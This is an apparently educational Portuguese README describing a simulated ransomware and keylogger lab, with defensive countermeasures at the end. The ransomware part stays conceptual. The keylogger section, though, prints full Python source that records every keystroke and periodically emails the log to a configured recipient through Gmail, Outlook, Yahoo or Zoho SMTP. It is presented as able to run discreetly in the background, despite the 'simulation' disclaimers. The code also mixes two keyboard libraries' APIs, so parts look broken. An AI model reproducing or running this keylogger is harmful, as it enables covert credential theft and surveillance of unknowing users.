# 🛡️ Laboratório Educacional de Simulação de Ameaças
## Ransomware Simulado & Keylogger Simulado

---

## ⚠️ Disclaimer de Responsabilidade

Este projeto foi desenvolvido exclusivamente para fins **educacionais e de pesquisa em cibersegurança defensiva (Blue Team)**.

Nenhum dos componentes aqui descritos deve ser utilizado para atividades maliciosas. O objetivo é compreender o comportamento de ameaças reais para **melhorar mecanismos de detecção, prevenção e resposta a incidentes**.

O uso indevido de qualquer conceito aqui apresentado é de total responsabilidade do usuário.

---

# 📌 Visão Geral

Este laboratório simula dois tipos comuns de ameaças:

- 🔒 Ransomware (simulação controlada)
- ⌨️ Keylogger (simulação controlada)

O foco está em:
- Entendimento técnico do funcionamento
- Identificação de indicadores de comprometimento (IoCs)
- Aplicação de estratégias defensivas

---

# 🔒 Ransomware Simulado

## 🧠 Concepção

O ransomware, em cenários reais, tem como objetivo:
- Negar acesso a dados do usuário
- Exigir pagamento para recuperação

Na simulação:
- Arquivos de teste são manipulados em ambiente controlado
- Uma transformação reversível representa a "criptografia"
- Uma mensagem de alerta simula o pedido de resgate

Funções escolhidas:
- Manipulação de arquivos → simular impacto
- Transformação de dados → representar criptografia
- Interface de alerta → simular engenharia social

---

## ⚙️ Implementação (Visão Conceitual)

A simulação segue etapas típicas observadas em ataques reais:

1. **Descoberta de arquivos**
   - Varredura de diretórios específicos
   - Seleção por extensão (ex: `.txt`, `.docx`)

2. **Transformação dos arquivos**
   - Substituição do conteúdo por dados alterados (reversíveis)
   - Armazenamento de metadados para reversão

3. **Geração de mensagem**
   - Arquivo ou janela simulando resgate
   - Linguagem que induz urgência

4. **Persistência (simulada)**
   - Execução automática controlada no ambiente de teste

> ⚠️ Nenhuma criptografia real destrutiva deve ser utilizada neste laboratório.

---

## 🎯 Resultados Esperados

- Arquivos de teste tornam-se inacessíveis (simulação)
- Mensagem de alerta é exibida
- Sistema permanece funcional (sem dano real)
- Processo pode ser revertido integralmente

---

## 🌐 Análise de Vetores de Ataque

Ransomware real geralmente chega via:

- 📧 Phishing (anexos maliciosos)
- 🌐 Downloads comprometidos
- 🔓 Exploração de vulnerabilidades (RDP, SMB)
- 📦 Software pirata ou adulterado
- 🔗 Links maliciosos

---

# ⌨️ Keylogger Simulado

## 🧠 Concepção

Keyloggers são usados para:
- Capturar credenciais
- Monitorar atividade do usuário

Na simulação:
- Eventos de teclado são registrados localmente
- Nenhuma captura sensível real deve ser realizada
- Dados são fictícios ou gerados artificialmente

---

## ⚙️ Implementação (Visão Conceitual)

Etapas simuladas:

1. **Captura de eventos**
   - Interceptação de entradas do teclado (ambiente controlado)

2. **Armazenamento local**
   - Escrita em arquivo de log

3. **Simulação de exfiltração**
   - Representação de envio (sem transmissão real)

4. **Execução discreta**
   - Processo em segundo plano (didático)

---

## 🎯 Resultados Esperados

- Arquivo de log contendo entradas simuladas
- Execução contínua enquanto ativo
- Baixo impacto perceptível ao usuário

---

# ⌨️ Anonymous Keylogger - Cybersecurity Project

---

## ⚠️ Disclaimer de Responsabilidade

Este projeto é destinado **exclusivamente para fins educacionais e testes de segurança autorizados**.  
O uso deste tipo de ferramenta para monitoramento não autorizado, coleta de dados ou qualquer atividade ilegal é **estritamente proibido** e pode violar leis e regulamentações vigentes.

---

## 🛡️ Project Overview

Uma implementação de keylogger com foco em **educação em cibersegurança**, demonstrando como funciona o monitoramento de teclado e os mecanismos de exfiltração de dados — sempre com ênfase em **privacidade, ética e defesa (Blue Team)**.

---

## 🔍 Description

Este keylogger captura entradas de teclado e simula o envio de logs via e-mail em intervalos regulares.  
A implementação demonstra conceitos como:

- Monitoramento de eventos de entrada
- Gerenciamento eficiente de dados (buffer)
- Comunicação segura via SMTP (SSL/TLS)
- Automação de envio de informações

---

## 🎯 Features

- 📧 **Suporte a múltiplos provedores SMTP**: Gmail, Outlook, Yahoo, Zoho  
- 🔐 **Transmissão segura**: Criptografia SSL/TLS  
- 📦 **Gerenciamento de buffer**: Controle eficiente de dados capturados  
- ⏱️ **Envio automático**: Logs enviados periodicamente  
- ⚠️ **Tratamento de erros**: Gestão robusta de exceções  
- 💻 **Compatibilidade multiplataforma**: Windows, Linux e macOS  
- 🕶️ **Operação discreta**: Pode ser configurado para execução em segundo plano  

---

## 🛠️ Technical Specifications

### 🔧 Core Components

- **Keyboard Monitoring**: Captura de teclas em tempo real (conceitualmente via bibliotecas como `pynput`)  
- **Email Integration**: Uso do protocolo SMTP com criptografia SSL/TLS  
- **Data Management**: Armazenamento local com envio automatizado  
- **Security Layer**: Comunicação criptografada  

---

### ⚙️ Configuration Parameters

```python
email_config = {
    'provider': 'gmail',                    # Provedor SMTP
    'sender_email': 'user@example.com',     # Email de origem
    'password': 'app_password',             # Senha de aplicativo (não usar senha real)
    'recipient_email': 'recipient@exemplo.com'  # Destino
}
```

---

### Outros provedores:

```python
# Outlook
outlook_config = {
    'provider': 'outlook',
    'sender_email': 'user@outlook.com',
    'password': 'password',
    'recipient_email': 'recipient@exemplo.com'
}

# Yahoo
yahoo_config = {
    'provider': 'yahoo',
    'sender_email': 'user@yahoo.com',
    'password': 'password',
    'recipient_email': 'recipient@exemplo.com'
}
```
---

---

### ▶️ Uso básico

```python
from keylogger import AnonymousKeylogger

config = {
    'provider': 'gmail',
    'sender_email': 'your_email@gmail.com',
    'password': 'app_password',
    'recipient_email': 'recipient@exemplo.com'
}

keylogger = AnonymousKeylogger(config)
keylogger.start_logging()
```
---

## 🖥 Código completo:

```python
import keyboard
import smtplib
import ssl
import time
import threading
from email.mime.text import MIMEText
from email.mime.multipart import MIMEMultipart
from email.mime.base import MIMEBase
from email import encoders
import os
import sys
from datetime import datetime

class AnonymousKeylogger:
    def __init__(self, email_config):
        self.email_config = email_config
        self.log_file = "keylog.txt"
        self.buffer = []
        self.buffer_size = 100
        self.send_interval = 300  # 5 minutos
        self.last_send_time = time.time()
        
    def get_smtp_config(self):
        """Retorna configurações SMTP baseadas no provedor"""
        providers = {
            'gmail': {
                'smtp_server': 'smtp.gmail.com',
                'port': 587
            },
            'outlook': {
                'smtp_server': 'smtp-mail.outlook.com',
                'port': 587
            },
            'yahoo': {
                'smtp_server': 'smtp.mail.yahoo.com',
                'port': 587
            },
            'zoho': {
                'smtp_server': 'smtp.zoho.com',
                'port': 587
            }
        }
        
        provider = self.email_config.get('provider', 'gmail')
        return providers.get(provider, providers['gmail'])
    
    def format_key(self, key):
        """Formata a tecla pressionada"""
        try:
            return key.char
        except AttributeError:
            if key == keyboard.Key.enter:
                return "\n"
            elif key == keyboard.Key.space:
                return " "
            elif key == keyboard.Key.backspace:
                return "[BACKSPACE]"
            elif key == keyboard.Key.delete:
                return "[DELETE]"
            else:
                return f"[{key.name}]"
    
    def on_press(self, key):
        """Função chamada quando uma tecla é pressionada"""
        formatted_key = self.format_key(key)
        self.buffer.append(formatted_key)
        
        # Escreve no arquivo local
        with open(self.log_file, "a", encoding="utf-8") as f:
            f.write(formatted_key)
        
        # Envia emails periodicamente
        if len(self.buffer) >= self.buffer_size or time.time() - self.last_send_time > self.send_interval:
            self.send_email()
    
    def send_email(self):
        """Envia o log por email"""
        try:
            if not os.path.exists(self.log_file):
                return
                
            with open(self.log_file, "r", encoding="utf-8") as f:
                content = f.read()
            
            if not content.strip():
                return
            
            # Configura o email
            smtp_config = self.get_smtp_config()
            
            message = MIMEMultipart()
            message["From"] = self.email_config['sender_email']
            message["To"] = self.email_config['recipient_email']
            message["Subject"] = f"Keylog - {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}"
            
            message.attach(MIMEText(content, "plain", "utf-8"))
            
            # Conecta ao servidor SMTP
            context = ssl.create_default_context()
            with smtplib.SMTP(smtp_config['smtp_server'], smtp_config['port']) as server:
                server.starttls(context=context)
                server.login(self.email_config['sender_email'], self.email_config['password'])
                server.sendmail(self.email_config['sender_email'], self.email_config['recipient_email'], message.as_string())
            
            # Limpa o buffer e o arquivo
            self.buffer.clear()
            with open(self.log_file, "w", encoding="utf-8") as f:
                f.write("")
            
            self.last_send_time = time.time()
            print(f"[{datetime.now().strftime('%Y-%m-%d %H:%M:%S')}] Email enviado com sucesso!")
            
        except Exception as e:
            print(f"Erro ao enviar email: {str(e)}")
    
    def start_logging(self):
        """Inicia o keylogger"""
        print("Keylogger iniciado. Pressione Ctrl+C para parar.")
        print("As teclas pressionadas serão enviadas periodicamente por email.")
        
        try:
            with keyboard.Listener(on_press=self.on_press) as listener:
                listener.join()
        except KeyboardInterrupt:
            print("\nKeylogger encerrado.")
            self.send_email()

# Exemplos de configuração para diferentes provedores

# Outlook
outlook_config = {
    'provider': 'outlook',
    'sender_email': 'seu_email@outlook.com',
    'password': 'sua_senha',
    'recipient_email': 'destinatario@exemplo.com'
}

# Yahoo
yahoo_config = {
    'provider': 'yahoo',
    'sender_email': 'seu_email@yahoo.com',
    'password': 'sua_senha',
    'recipient_email': 'destinatario@exemplo.com'
}

# Zoho
zoho_config = {
    'provider': 'zoho',
    'sender_email': 'seu_email@seusite.com',
    'password': 'sua_senha',
    'recipient_email': 'destinatario@exemplo.com'
}

# Para usar, basta chamar:
# keylogger = AnonymousKeylogger(outlook_config)
# keylogger.start_logging()
```

---

## 🌐 Análise de Vetores de Ataque

Keyloggers reais são distribuídos via:

- 📧 Phishing com anexos
- 🧩 Extensões maliciosas de navegador
- 📦 Softwares trojanizados
- 🔗 Downloads drive-by
- 🔓 Exploração de falhas no sistema

---

# 🛡️ Medidas de Prevenção e Contramedidas

## 🧠 EDR e Antivírus

Ferramentas modernas utilizam:

- 🔍 Detecção heurística
- 🧬 Análise comportamental
- 🚨 Identificação de padrões anômalos:
  - Escrita massiva de arquivos
  - Captura de input em background
  - Criação suspeita de processos

---

## 🔥 Firewall e Monitoramento de Tráfego

- Bloqueio de conexões de saída suspeitas
- Inspeção de DNS e HTTP/HTTPS
- Detecção de exfiltração de dados
- Uso de proxies e SIEM

---

## 🧪 Sandboxing

- Execução isolada de arquivos suspeitos
- Observação de comportamento:
  - Alteração de arquivos
  - Tentativas de persistência
  - Comunicação externa

---

## 🎓 Conscientização de Usuários

- Treinamento contra phishing
- Boas práticas:
  - Não abrir anexos desconhecidos
  - Verificar URLs
  - Evitar software não confiável

---

## 🔐 Hardening do Sistema

- Privilégios mínimos (Least Privilege)
- Desativação de serviços desnecessários
- Atualizações regulares
- Controle de execução de aplicações

---

## 💾 Backup e Recuperação

- Backups offline e versionados
- Testes periódicos de restauração
- Política de recuperação rápida

---

# 📊 Conclusão

Este laboratório permite compreender:

- Como ameaças operam em nível comportamental
- Quais são seus impactos no sistema
- Como detectá-las e mitigá-las

O foco deve sempre ser:
> **Prevenção, Detecção e Resposta — nunca exploração.**

---
